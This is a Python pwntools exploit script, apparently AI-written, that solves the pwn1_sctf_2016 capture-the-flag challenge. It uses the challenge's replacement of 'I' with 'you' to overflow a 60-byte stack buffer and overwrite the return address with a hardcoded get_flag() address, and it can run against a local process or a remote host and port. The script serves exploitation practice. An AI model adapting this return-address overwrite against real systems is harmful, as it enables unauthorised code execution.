#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
pwn1_sctf_2016 - Stack Buffer Overflow with Character Expansion (AI-Enhanced)
================================================================================

Target Binary: pwn1_sctf_2016 (32-bit ELF, i386)
Vulnerability Type: Stack Buffer Overflow via Character Replacement
Architecture: i386 (32-bit Linux)

Binary Protections:
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)

Vulnerability Analysis:
    The vuln() function uses fgets() to read user input, but then performs
    character replacement: every 'I' character is replaced with 'you'.

    This causes a 3x expansion of the payload:
    - Input:  'I' (1 byte)
    - Output: 'you' (3 bytes)

    The buffer is 0x3c (60) bytes. By sending 'I' characters, we can
    effectively overflow the buffer even with fgets() length limit.

Exploitation Strategy:
    1. Calculate expansion: 20 'I' chars = 60 bytes (fills buffer exactly)
    2. Add 4 bytes for saved ebp
    3. Add 4 bytes for return address (get_flag function)
    4. Total: 20 'I's + 'AAAA' + p32(get_flag)

Memory Layout:
    [buffer 0x3c bytes] [saved ebp 4 bytes] [return address 4 bytes]

Character Expansion Math:
    - Buffer size: 0x3c = 60 bytes
    - fgets() limit: 32 bytes (but expansion happens after)
    - 20 'I' chars -> 60 bytes 'youyouyou...'
    - This exactly fills the buffer
    - Additional bytes overflow to return address

Target Function:
    get_flag() calls system("cat flag.txt")

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *
import argparse

# Context setup for 32-bit x86
context.arch = 'i386'
context.os = 'linux'
context.log_level = 'info'

# Configuration
BINARY_PATH = './pwn1_sctf_2016'


class Pwn1SCTF2016Exploit:
    """Exploit class for pwn1_sctf_2016 character expansion vulnerability"""

    def __init__(self, target=None, port=None, debug=False):
        """
        Initialize exploit

        Args:
            target: Remote host IP (None for local)
            port: Remote port (None for local)
            debug: Enable GDB debugging
        """
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None

    def connect(self):
        """Establish connection to target"""
        if self.target and self.port:
            self.io = remote(self.target, self.port)
            log.info(f"Connected to {self.target}:{self.port}")
        else:
            self.io = process(BINARY_PATH)
            log.info("Started local process")

            if self.debug:
                gdb.attach(self.io, '''
                    b *0x080491af
                    c
                ''')

    def exploit(self):
        """
        Execute the character expansion overflow exploit

        The vuln() function:
        1. Reads input with fgets(buf, 32, stdin)
        2. Replaces 'I' with 'you' (3x expansion)
        3. Buffer is 0x3c bytes

        Exploitation:
        - 20 'I' characters expand to 60 bytes (fills buffer)
        - Add 4 bytes for saved ebp
        - Add 4 bytes for return address
        """
        log.info("=" * 60)
        log.info("Starting Character Expansion Overflow Exploit")
        log.info("=" * 60)

        # Target function: get_flag() - need to find actual address
        # Common pattern: look for system("cat flag.txt") call
        get_flag_addr = 0x8048F0D  # Verify this address with analysis

        log.info(f"Buffer size: 0x3c (60 bytes)")
        log.info(f"Character expansion: 'I' -> 'you' (3x)")
        log.info(f"Target function: get_flag() @ {hex(get_flag_addr)}")

        # Calculate payload
        # 20 'I' chars = 60 bytes after expansion (fills buffer exactly)
        # 4 bytes saved ebp
        # 4 bytes return address

        log.info("Building payload...")
        log.info("  - 20 'I' characters -> 60 bytes 'youyouyou...'")
        log.info("  - 4 bytes saved ebp")
        log.info("  - 4 bytes return address")

        # Construct payload
        payload = b'I' * 20      # 60 bytes after expansion
        payload += b'AAAA'       # saved ebp (4 bytes)
        payload += p32(get_flag_addr)  # return address

        log.info(f"Payload input size: 28 bytes")
        log.info(f"Payload expanded size: 68 bytes (60 + 4 + 4)")

        # Send payload
        log.info("Sending payload...")
        self.io.sendline(payload)

        log.success("Payload sent! Waiting for flag...")

        # Receive output
        try:
            output = self.io.recvall(timeout=5)
            log.success(f"Output:\n{output.decode(errors='ignore')}")
        except:
            pass

        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description='pwn1_sctf_2016 Character Expansion Overflow Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp.py

    Remote exploitation:
        python3 exp.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp.py -d

Note:
    The 'I' character is replaced with 'you', causing 3x expansion.
    This allows us to overflow the buffer even with fgets() limit.
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true',
                        help='Enable GDB debugging')

    args = parser.parse_args()

    # Create and run exploit
    exploit = Pwn1SCTF2016Exploit(
        target=args.target,
        port=args.port,
        debug=args.debug
    )

    try:
        exploit.connect()
        exploit.exploit()
        exploit.interactive()

    except KeyboardInterrupt:
        log.info("Exploit interrupted by user")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()
